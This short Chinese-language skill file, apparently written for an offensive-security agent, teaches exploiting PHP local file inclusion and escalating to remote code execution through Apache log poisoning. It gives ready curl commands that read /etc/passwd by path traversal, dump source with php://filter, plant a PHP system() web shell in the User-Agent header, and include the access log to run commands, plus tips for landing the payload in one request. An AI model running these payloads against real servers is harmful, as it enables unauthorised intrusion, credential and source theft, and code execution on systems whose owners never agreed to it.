---
name: file-inclusion
description: "文件包含 LFI 与日志投毒 RCE"
---

# 文件包含与日志投毒 (LFI → RCE)

- **先分清“读”还是“包含”**：`readfile`/`file_get_contents` 只能读源码（用 `php://filter` base64 变灰盒）；只有 `include`/`require` 语义才能靠 `data://`、`/proc/self/environ` 或日志投毒 RCE。
- **日志投毒五铁律**：① 一次请求成型不先探；② 避开双引号（Apache 会转义）；③ `short_open_tag=On` 时 `<?` 都会解析，脏日志需重启清空；④ `file_exists()` 会挡 wrapper，用真实相对路径；⑤ 验证后停刷。

```bash
curl -s -m 8 "http://<HOST>:<PORT>/?<PARAM>=../../../../etc/passwd" | head -5
curl -s -m 8 "http://<HOST>:<PORT>/?<PARAM>=php://filter/convert.base64-encode/resource=index.php" | base64 -d | head -40
# 一次成型 UA 日志投毒（无双引号）
curl -s -m 8 "http://<HOST>:<PORT>/" -H 'User-Agent: <?=system($_GET[1])?>'
curl -s -m 8 "http://<HOST>:<PORT>/?<PARAM>=../../../../var/log/apache2/access.log&1=id"
```
- **判据**：base64 解出明文源码，或包含日志后返回 `uid=`（若仅回显日志文本说明非 `include`）。

